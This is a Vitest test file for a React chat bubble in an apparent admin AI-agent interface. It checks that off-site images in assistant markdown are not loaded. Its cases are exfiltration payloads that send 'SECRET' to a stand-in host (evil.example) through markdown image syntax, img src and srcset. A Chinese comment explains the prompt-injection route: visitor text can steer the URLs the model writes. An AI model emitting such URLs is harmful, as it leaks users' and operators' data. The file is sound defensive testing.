import { describe, expect, it } from "vitest";
import { renderToStaticMarkup } from "react-dom/server";
import { MessageBubble } from "../src/components/admin/agent/MessageBubble";

// 助理寫的 markdown 裡的圖片網址是模型決定的,而模型讀得到訪客寫的字。瀏覽器一畫出來就會去抓,
// 網址裡帶什麼就送出去什麼,沒有人按過任何東西。所以只畫自己站上的圖。

const html = (text: string) => renderToStaticMarkup(<MessageBubble variant="assistant">{text}</MessageBubble>);
/** 瀏覽器不用人按就會去抓的網址。 */
const loads = (markup: string) => [...markup.matchAll(/\s(?:src|srcset|poster|href)="([^"]*)"/gi)].map((match) => match[1]);

describe("助理回答裡的圖片", () => {
  it.each([
    "![x](https://evil.example/?q=SECRET)",
    "![x](//evil.example/?q=SECRET)",
    "![x](/\\evil.example/?q=SECRET)",
    '<img src="https://evil.example/?q=SECRET">',
    '<picture><source srcset="https://evil.example/?q=SECRET"><img src="/api/files/a.jpg"></picture>',
    '<img src="/api/files/a.jpg" srcset="https://evil.example/?q=SECRET 2x">',
  ])("外站的不載入:%s", (text) => {
    expect(loads(html(text)).filter((url) => /evil/.test(url!))).toEqual([]);
  });

  it("外站的寫成看得見的網址;自己站上的照畫", () => {
    expect(html("![流程圖](https://evil.example/a.png)")).toContain("https://evil.example/a.png");
    expect(html("![流程圖](https://evil.example/a.png)")).toContain("流程圖");
    expect(loads(html("![貓](/api/files/core/2026/09/a.jpg)"))).toContain("/api/files/core/2026/09/a.jpg");
  });
});
